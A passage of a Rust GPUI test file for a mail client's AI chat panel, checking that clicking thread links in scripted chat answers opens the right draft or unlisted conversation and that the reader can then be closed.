        scope: pigeon_ui::MailboxScope::UnifiedDrafts,
        ..Default::default()
    });
    let draft = drafts[0].id;
    chat.click("ai-chat-input");
    let link = format!("[My draft](pigeon://thread/{draft})");
    chat.ask("What did I write?", [says(link)]);
    chat.click_answer();
    let place = |chat: &Chat| {
        let workspace = &chat.workspace;
        workspace.read_with(&chat.cx, |it, _| {
            (it.mail_folder(), it.selected_thread_id())
        })
    };
    assert_eq!(place(&chat), (MailFolder::Drafts, Some(draft)));
    assert!(chat.shows(&format!("thread-row-{draft}")));
}

/// Mail of an account whose mail was turned off is in no list, and a link still opens it.
#[gpui::test]
fn a_conversation_that_no_list_has_can_be_closed(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let store = chat.mailbox.store.clone();
    let other = support::add_account(&store, "old@example.com");
    let inbox = support::add_folder(&store, other, &["INBOX"], Some(SystemRole::Inbox));
    let other = support::Mailbox {
        store: store.clone(),
        account_id: other,
        inbox,
        dir: tempfile::TempDir::new().expect("tempdir"),
    };
    let unlisted = other.deliver(support::Letter::default());
    let account = store.get_account(other.account_id).expect("read");
    let mut account = account.expect("the account");
    account.settings.mail_enabled = false;
    store.upsert_account(&account).expect("turn mail off");
    settle(&mut chat.cx);

    chat.ask(
        "Which?",
        [says(format!("[Old](pigeon://thread/{unlisted})"))],
    );
    chat.click_answer();
    let open = |chat: &Chat| {
        let workspace = &chat.workspace;
        workspace.read_with(&chat.cx, |it, _| it.selected_thread_id())
    };
    assert_eq!(open(&chat), Some(unlisted));
    assert!(!chat.shows(&format!("thread-row-{unlisted}")));
    chat.click("reader-close");
    assert_eq!(open(&chat), None);
    assert!(chat.shows("reader-empty"));
    chat.cx.simulate_keystrokes("j");
    assert!(open(&chat).is_some_and(|id| id != unlisted));
}
